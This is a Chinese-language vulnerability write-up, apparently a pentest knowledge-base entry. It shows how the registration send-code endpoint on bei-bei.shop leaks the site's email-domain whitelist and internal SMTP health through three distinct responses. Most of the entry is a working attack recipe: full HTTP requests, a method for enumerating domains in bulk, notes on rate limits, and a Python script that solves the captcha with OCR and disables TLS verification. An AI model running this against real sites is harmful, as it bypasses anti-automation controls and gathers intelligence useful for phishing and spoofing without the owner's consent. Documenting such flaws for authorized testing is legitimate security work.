# 注册发码接口三态 oracle：邮箱域白名单 + 内部 SMTP 健康状态泄露

## 结论

`POST /api/auth/register/send-code` 无需登录、无需账号，只要过图形码，就用**明文字段的三态响应**回答三件不同的事：

| HTTP | body | 真实语义 |
|---|---|---|
| 200 | `{"ok":true}` | 域名在服务端**白名单**内，且 SMTP 投递成功（真实外发了一封邮件） |
| 400 | `{"error":"此邮箱不支持注册"}` | 域名**不在白名单**（业务拒绝，零投递尝试） |
| 500 | `{"error":"验证码发送失败，请检查邮箱服务配置后重试","ok":false}` | 域名**在白名单**内，但服务端 SMTP 投递失败 → 把内部邮件服务故障明文告诉匿名调用方 |

两个判据各自独立，可分开用：
- **域 oracle**：400 vs (500/200) ⇒ 该邮箱域是否被放行。可零成本批量枚举放行域（只打 400/500，不触发真实外发）。
- **邮件服务健康探针**：同一放行域、同一时间窗内 200 vs 500 ⇒ 内部 SMTP 是否可用。500 的文案还直接点名「请检查邮箱服务配置」，等于把运维内部故障暴露给外部。

## 前置条件

- 目标为 bei-bei.shop 同模板（Next.js App Router 自研认证面）；`/api/auth/captcha` 存在且回 `x-captcha-server-time`。
- 零账号、零 Cookie、零 Token 起步。
- **必须直连**：`curl --noproxy '*'` / `requests(trust_env=False)` / `http.client` 直连。平台 mitm 代理对该域 TLS 握手 EOF，会给出全阴性假结论。
- 需过图形码：320x112、5 位字母数字 PNG，无噪点；`ddddocr 1.6.1` 或 tesseract 多阈值投票均可稳定识别（同模板姊妹实例可参考 kb 27894 / 27864）。
- 串行 ≥2s；**200 分支会真实外发邮件**，验证时只用自有信箱，勿对真实用户邮箱打。

## 指纹核对（四条全中才是本打法）

1. `HEAD /api/auth/captcha?purpose=register&clock=<18字节hex>` → 200 + 响应头 `x-captcha-server-time: <13位毫秒>`（无 body）。
2. `GET /api/auth/captcha?purpose=register&id=<上一步时间>_<同一clock>` → 200 `image/png`（320x112，约 16KB）+ `Set-Cookie: bebei_captcha_register=<JWT>`。
3. `POST /api/auth/register/send-code` 接受 JSON `{"captcha":"<码>","email":"<邮箱>"}`，且**只校验码值是否匹配挑战 Cookie**。
4. 三态文案为本条判据；若目标文案被统一成单一错误（如一律 200/一律 400），本条自然失效，转看响应长度/时延差分。

## 复现步骤（完整 HTTP 契约）

### 步骤 1：取服务端时钟（不要用本地时间）

```
HEAD /api/auth/captcha?purpose=register&clock=<openssl rand -hex 18> HTTP/2
Host: bei-bei.shop
Referer: https://bei-bei.shop/register
Origin: https://bei-bei.shop
-c jar.txt -b jar.txt
```

→ 200，响应头 `X-Captcha-Server-Time: 1762xxxxxxx`（13 位毫秒）。**这个值就是下一步 id 的前缀。**

### 步骤 2：取图并绑定挑战 Cookie

```
GET /api/auth/captcha?purpose=register&id=<上一步ServerTime>_<同一个clock> HTTP/2
Host: bei-bei.shop
Accept: image/*
Referer: https://bei-bei.shop/register
Origin: https://bei-bei.shop
-c jar.txt -b jar.txt
```

→ 200 `image/png`（320x112），`Set-Cookie: bebei_captcha_register=<sig>`。
**同一个 jar 贯穿全程**，挑战 Cookie 一次性、有 TTL，每发一次请求都要重新取图。

### 步骤 3：OCR 出码后发码

```
POST /api/auth/register/send-code HTTP/2
Host: bei-bei.shop
Content-Type: application/json
Origin: https://bei-bei.shop
Referer: https://bei-bei.shop/register
Cookie: bebei_captcha_register=<上一步 JWT>

{"captcha":"<OCR结果>","email":"<探测邮箱>"}
```

### 步骤 4：三态判读（必须同时间窗、同出口、逐发重新取图）

| 发码 body 的 email | 实测响应 | 判读 |
|---|---|---|
| `<自有>@163.com` | `HTTP 500 {"error":"验证码发送失败，请检查邮箱服务配置后重试","ok":false}` | 163.com **在白名单**，但服务端 SMTP 投递失败 → 内部邮件服务故障被明文泄露 |
| `<随机>@fldubai.com`（一次性邮箱域） | `HTTP 400 {"error":"此邮箱不支持注册"}` | 域**不在白名单** |
| `<自有>@gmail.com` / `@qq.com` | `HTTP 200 {"ok":true}` | 域**在白名单**且投递健康（此步真实外发，务必用自有信箱） |

判据成立的关键是**同窗口内的阳性对照**：必须至少拿到一次 200（放行域 + 健康通道）和一次 400（非放行域）。若某放行域回 500 而另一放行域回 200，则 500 是投递层故障而非白名单判定 —— 这正是「邮件服务配置状态泄露」的证据。反之若所有域都回 500，只能证明域白名单，不能证明 SMTP 健康状态差异。

### 步骤 5（可选）：批量域枚举的省成本打法

只做域白名单枚举时，全部命中 400/500 分支，不会触发真实外发：
- 对候选域各发一次，记录 HTTP 码与 body；
- 400 = 拒；500/200 = 放行；
- 严格串行 ≥2s、单入口总数按授权约束控制，避免把「发码」打成邮件轰炸面。

## 可复用脚本骨架（python3 + ddddocr）

```python
import http.client, json, ssl, os, time
import ddddocr

HOST = "bei-bei.shop"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
CTX  = ssl._create_unverified_context()
ocr  = ddddocr.DdddOcr(show_ad=False)
cookies = {}

def conn():
    return http.client.HTTPSConnection(HOST, 443, timeout=20, context=CTX)

def set_cookie(resp):
    for k, v in resp.getheaders():
        if k.lower() == "set-cookie":
            name, _, rest = v.partition("=")
            cookies[name.strip()] = rest.split(";", 1)[0]

def cookie_hdr():
    return "; ".join(f"{k}={v}" for k, v in cookies.items())

def get_captcha():
    clock = os.urandom(18).hex()
    c = conn()
    c.request("HEAD", f"/api/auth/captcha?purpose=register&clock={clock}",
              headers={"Host": HOST, "User-Agent": UA,
                       "Referer": f"https://{HOST}/register", "Origin": f"https://{HOST}"})
    r = c.getresponse(); r.read(); set_cookie(r)
    st = r.getheader("x-captcha-server-time")
    if not st:
        raise RuntimeError(f"no x-captcha-server-time: {r.status}")
    c = conn()
    c.request("GET", f"/api/auth/captcha?purpose=register&id={st}_{clock}",
              headers={"Host": HOST, "User-Agent": UA, "Accept": "image/*",
                       "Referer": f"https://{HOST}/register", "Origin": f"https://{HOST}",
                       "Cookie": cookie_hdr()})
    r = c.getresponse(); png = r.read(); set_cookie(r)
    if r.status != 200 or not png.startswith(b"\x89PNG"):
        raise RuntimeError(f"captcha fetch failed: {r.status} {len(png)}B")
    return ocr.classification(png)

def send_code(email, tries=3):
    for _ in range(tries):
        code = get_captcha()
        if len(code) != 5:
            time.sleep(2); continue
        body = json.dumps({"captcha": code, "email": email})
        c = conn()
        c.request("POST", "/api/auth/register/send-code", body=body,
                  headers={"Host": HOST, "User-Agent": UA,
                           "Content-Type": "application/json",
                           "Origin": f"https://{HOST}", "Referer": f"https://{HOST}/register",
                           "Cookie": cookie_hdr()})
        r = c.getresponse(); data = r.read().decode("utf-8", "replace")
        time.sleep(2)
        if r.status in (200, 400, 500) and "验证码" not in data:
            continue              # 码错误会走另一条文案，重取图重试
        return r.status, data
    raise RuntimeError("captcha OCR failed 3x")

for mail in ["<自有>@163.com", "<随机>@fldubai.com", "<自有>@gmail.com"]:
    print(mail, send_code(mail))
    time.sleep(3)
```

判读：脚本里 5 位码被服务端判错时不会直接返回三态文案（通常是 `captcha_invalid`/`captcha_required` 类），重取图即可；只有出现「此邮箱不支持注册」/「验证码发送失败…」/`ok:true` 才是三态命中。

## 判据与常见失败原因

- **跳过 HEAD 直接 GET** → 400「Captcha image unavailable」，误判「接口挂了」。两步契约缺一不可。
- **id 前缀用本地时间** → 拿不到图或被拒；必须用 `x-captcha-server-time`。
- **取图与提交不用同一个 cookie jar** → 挑战对不上，回 `captcha_required`/`captcha_invalid`，看起来像「码不对」。
- **同一张码重复用** → 挑战一次性，已被消费；每次发码都要重新取图。
- **漏 `Origin`/`Referer`** → 同源校验拒绝。
- **走平台 mitm 代理** → TLS EOF / 空回，全阴性假结论。必须 `--noproxy '*'`。
- **同 IP 猛打** → 触发 IP 级限流（同模板约 7 次/15 分钟窗口），把「限流」误判成「域被拒」。
- **把 500 当「域被拒」** → 错。400 才是域不在白名单；500 是域放行但投递失败，两者语义完全不同，是本条的核心价值。
- **把 200 当「账号已注册」** → 错。本接口不判账号存在性；200 只说明域放行且通道健康。要判账号状态需另找登录/注册接口的差分（参考 kb 27722 / 27407 的邮箱存在性 oracle）。
- **只跑单个域就下结论** → 单点 500 无法区分「域被拒」和「SMTP 故障」；必须至少三条对照（非放行域 400、放行域 200、异常放行域 500）。

## 影响与定级边界

- 泄露内容：服务端邮箱域名白名单（可通过 400/500 分叉零成本枚举）+ 内部邮件服务投递健康状态（500 文案直接指向「邮箱服务配置」）。
- 不泄露：账号是否存在、验证码内容、SMTP 凭据、白名单以外的内部主机信息。
- 定级 low：仅信息泄露，无可直接利用的越权/写入面；但对社工（挑白名单域做可信发信人仿冒）与运维侦察（定位邮件服务故障窗口）有实用价值。
- 关联：同目标图形码两步协议与 OCR 过闸见 kb 27894（登录面）；同模板姊妹实例见 kb 27864。本条只覆盖发码接口的三态泄露，不重复其内容。